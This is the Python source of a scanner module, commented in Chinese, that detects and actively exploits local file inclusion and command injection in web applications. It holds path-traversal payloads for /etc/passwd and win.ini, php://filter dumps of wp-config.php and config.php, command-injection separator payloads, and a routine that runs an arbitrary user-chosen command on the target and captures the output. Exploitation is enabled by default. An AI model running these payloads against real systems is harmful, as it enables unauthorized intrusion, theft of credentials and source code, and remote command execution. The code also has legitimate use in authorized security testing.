"""
本地文件包含（LFI）/ 命令注入检测 + 利用
Author: 火柴 | GitHub: huocai250

v12.2（config.exploit=True 默认开启）：
  - LFI 命中后抓取文件内容片段作为证据，并尝试 php://filter 读源码；
  - 命令注入命中后用 `echo 标记; <cmd>; echo 标记` 执行 --exploit-cmd（默认 id）
    并把真实回显写进证据 —— 即拿到命令执行结果，而不是只报「疑似」；
  - 无回显场景补时延判定（sleep / ping），覆盖盲注。
纯检测模式（--no-exploit）只做签名匹配。
"""
import re
import base64
import time
import statistics
from core.scanner import BaseScanner
from core.colors import log
from utils.http import Raw, build_url, encode_form

LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    Raw("..%2F..%2F..%2F..%2Fetc%2Fpasswd"),   # 预编码：wire 原样
    Raw("..%252F..%252F..%252F..%252Fetc%252Fpasswd"),  # 双重编码
    "/etc/passwd",
    "....//....//....//....//etc/passwd",
    Raw("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
    "..\\..\\..\\..\\windows\\win.ini",
    "C:\\windows\\win.ini",
    Raw("%2e%2e%5c%2e%2e%5cwindows%5cwin.ini"),
    "/proc/self/environ",
    "/etc/hosts",
]

LFI_PARAMS = ["file", "page", "include", "path", "doc", "document",
              "folder", "root", "pg", "style", "template", "php_path",
              "load", "read", "lang", "locale", "module", "view",
              "filename", "src", "conf", "url"]

LFI_SIGNATURES = [
    r"root:.*:0:0:", r"\[boot loader\]", r"\[fonts\]",
    r"daemon:.*:/usr", r"/bin/bash", r"/bin/sh",
    r"for 16-bit app support", r"\[extensions\]",
    r"PATH=", r"localhost\s+127\.0\.0\.1",
]

# 用于 php://filter 读源码时识别 base64 片段
PHP_FILTER_TARGETS = ["index.php", "config.php", "config.inc.php",
                      "wp-config.php", "/etc/passwd"]

CMD_PARAMS = ["cmd", "exec", "command", "execute", "ping", "query",
              "jump", "code", "reg", "do", "func", "exp", "host", "ip",
              "system", "run", "shell"]

CMD_SIGNATURES = [
    r"uid=\d+.*gid=\d+", r"groups=\d+",
    r"PING.*127\.0\.0\.1.*bytes of data",
    r"Windows IP Configuration", r"volume serial number",
]

BLIND_SLEEP = 5


def build_cmd_payloads(cmd: str):
    """跨 Linux/Windows 的命令拼接变体。

    %0a 变体是预编码（Raw）：wire 上原样 %0a、服务端解码成换行；
    命令本身先 quote，避免空格等字符破坏 Raw 串的单层编码。
    """
    from urllib.parse import quote
    return [
        f"; {cmd}",
        f"| {cmd}",
        f"&& {cmd}",
        f"`{cmd}`",
        f"$({cmd})",
        Raw(f"%0a{quote(cmd, safe='')}"),
        f"& {cmd}",
        f";{cmd};",
    ]


def build_marked_command(cmd: str):
    """带起止标记的命令：便于从响应里精确抠出命令回显。"""
    start, end = "wvsCMDSTART", "wvsCMDEND"
    return [
        (f"; echo {start}; {cmd}; echo {end}", start, end),
        (f"| echo {start}; {cmd}; echo {end}", start, end),
        (f"& echo {start}& {cmd}& echo {end}", start, end),
        (f"$(echo {start};{cmd};echo {end})", start, end),
    ]


class LFIScanner(BaseScanner):
    name = "lfi"

    def run(self):
        exploit = getattr(self.config, "exploit", True)
        log("INFO", f"LFI / 命令注入检测（利用级={'开' if exploit else '关'}）...")
        lfi_targets = self._targets(LFI_PARAMS)
        cmd_targets = self._targets(CMD_PARAMS)
        self.map(self._test_lfi, lfi_targets)
        self.map(self._test_cmd, cmd_targets)

    def _targets(self, common):
        out = []
        seen = set()
        for ip in self.ctx.injection_points:
            for pname in ip["params"]:
                key = (ip["url"], ip["method"], pname)
                if key not in seen:
                    seen.add(key)
                    out.append((ip["url"], ip["method"], dict(ip["params"]), pname))
        for pname in common:
            key = (self.target, "GET", pname)
            if key not in seen:
                seen.add(key)
                out.append((self.target, "GET", {pname: "1"}, pname))
        return out

    def _req(self, method, url, params):
        if method == "POST":
            # encode_form 保留 Raw 预编码 payload 的单层编码（见 utils.http.Raw）
            return self.post(url, data=encode_form(params),
                             headers={"Content-Type":
                                      "application/x-www-form-urlencoded"})
        return self.get(build_url(url, params))

    # ---------- LFI ----------

    def _test_lfi(self, target):
        url, method, params, pname = target
        exploit = getattr(self.config, "exploit", True)
        for payload in LFI_PAYLOADS:
            test = dict(params); test[pname] = payload
            r = self._req(method, url, test)
            if r is None or not r.text:
                continue
            sign = self._match_sig(r.text)
            if not sign:
                continue
            content = self._snippet(r.text, sign)
            log("VULN", f"[LFI] 参数: {pname} | {payload}")
            self.add("文件包含", "CRITICAL",
                     f"[LFI] 参数 '{pname}' 存在本地文件包含（{payload}）",
                     evidence=f"Payload: {payload} @ {url}\n{content}",
                     url=url, confidence="确认", tag=f"lfi:{pname}@{url}")
            self.ctx.store.add_file(url, payload, content[:400])
            if exploit:
                self._php_filter_dump(url, method, params, pname)
            return f"lfi:{pname}@{url}"
        return None

    def _php_filter_dump(self, url, method, params, pname):
        """php://filter 读源码（base64 回显）。"""
        for target in PHP_FILTER_TARGETS:
            payload = "php://filter/convert.base64-encode/resource=" + target
            r = self._req(method, url, {**params, pname: payload})
            if r is None or not r.text:
                continue
            blob = self._b64_text(r.text)
            if not blob:
                continue
            log("VULN", f"[LFI-源码] php://filter 读取 {target}")
            self.add("文件包含", "CRITICAL",
                     f"[LFI] php://filter 读取源码成功: {target}",
                     evidence=f"payload={payload}\n{blob[:400]}", url=url,
                     confidence="确认", tag=f"lfi-src:{target}@{url}")
            self.ctx.store.add_file(url, f"php://filter:{target}", blob[:400])
            return

    @staticmethod
    def _b64_text(text):
        for m in re.finditer(r"[A-Za-z0-9+/=\s]{80,}", text):
            raw = re.sub(r"\s+", "", m.group(0))
            try:
                dec = base64.b64decode(raw + "=" * (-len(raw) % 4), validate=False)
            except Exception:
                continue
            s = dec.decode("utf-8", "ignore")
            if any(k in s for k in ("<?php", "root:", "define(", "password")):
                return s[:400]
        return ""

    def _match_sig(self, text):
        for p in LFI_SIGNATURES:
            if re.search(p, text, re.I):
                return p
        return ""

    @staticmethod
    def _snippet(text, sign, span=300):
        m = re.search(sign, text, re.I)
        if not m:
            return text[:span]
        start = max(0, m.start() - 60)
        return text[start:m.end() + span].strip()

    # ---------- 命令注入 ----------

    def _test_cmd(self, target):
        url, method, params, pname = target
        exploit = getattr(self.config, "exploit", True)
        for payload in build_cmd_payloads("id") + build_cmd_payloads("whoami"):
            test = dict(params); test[pname] = payload
            r = self._req(method, url, test)
            if r is None or not r.text:
                continue
            if any(re.search(p, r.text, re.I) for p in CMD_SIGNATURES):
                log("VULN", f"[命令注入] 参数: {pname} | {payload}")
                if exploit:
                    self.add("命令注入", "CRITICAL",
                             f"[RCE] 参数 '{pname}' 存在命令注入",
                             f"Payload: {payload} @ {url}", url=url,
                             confidence="确认", tag=f"cmd:{pname}@{url}")
                    self._exec_cmd(url, method, params, pname)
                else:
                    self.add("命令注入", "HIGH",
                             f"参数 '{pname}' 疑似命令注入（检测到命令输出特征）",
                             f"Payload: {payload} @ {url}", url=url,
                             confidence="疑似", tag=f"cmd:{pname}@{url}")
                return f"cmd:{pname}@{url}"

        if exploit and self._cmd_blind(url, method, params, pname):
            self.add("命令注入", "HIGH",
                     f"[RCE-盲注] 参数 '{pname}' 存在时延型命令注入",
                     f"sleep {BLIND_SLEEP}s 造成稳定延迟 @ {url}", url=url,
                     confidence="疑似", tag=f"cmd-blind:{pname}@{url}")
            return f"cmd-blind:{pname}@{url}"
        return None

    def _exec_cmd(self, url, method, params, pname):
        """执行 --exploit-cmd 并抓回显（带起止标记，跨平台）。"""
        cmd = getattr(self.config, "exploit_cmd", "id") or "id"
        for payload, start, end in build_marked_command(cmd):
            r = self._req(method, url, {**params, pname: payload})
            if r is None or not r.text:
                continue
            m = re.search(re.escape(start) + r"(.*?)" + re.escape(end),
                          r.text, re.S)
            out = (m.group(1).strip() if m else "")
            # 过滤「把 payload 原样回显」造成的假阳性
            if not out or out == cmd.strip() or "echo" in out.lower():
                continue
            log("VULN", f"[RCE-执行] {cmd} → {out.splitlines()[0][:80]}")
            self.add("命令注入", "CRITICAL",
                     f"[RCE] 已执行命令 `{cmd}` 并取得回显",
                     evidence=f"payload={payload}\noutput:\n{out[:600]}",
                     url=url, confidence="确认",
                     tag=f"rce-exec:{pname}@{url}")
            return out
        return ""

    def _cmd_blind(self, url, method, params, pname):
        """时延盲注：基线 vs sleep，跨 Linux/Windows。"""
        times = []
        for _ in range(2):
            t0 = time.time()
            self._req(method, url, dict(params))
            times.append(time.time() - t0)
        base = statistics.median(times) if times else 0.0
        for payload in (f"; sleep {BLIND_SLEEP}", f"| sleep {BLIND_SLEEP}",
                        f"& ping -n {BLIND_SLEEP + 1} 127.0.0.1"):
            t0 = time.time()
            r = self._req(method, url, {**params, pname: payload})
            elapsed = time.time() - t0
            if r is not None and elapsed >= base + BLIND_SLEEP * 0.7:
                return True
        return False
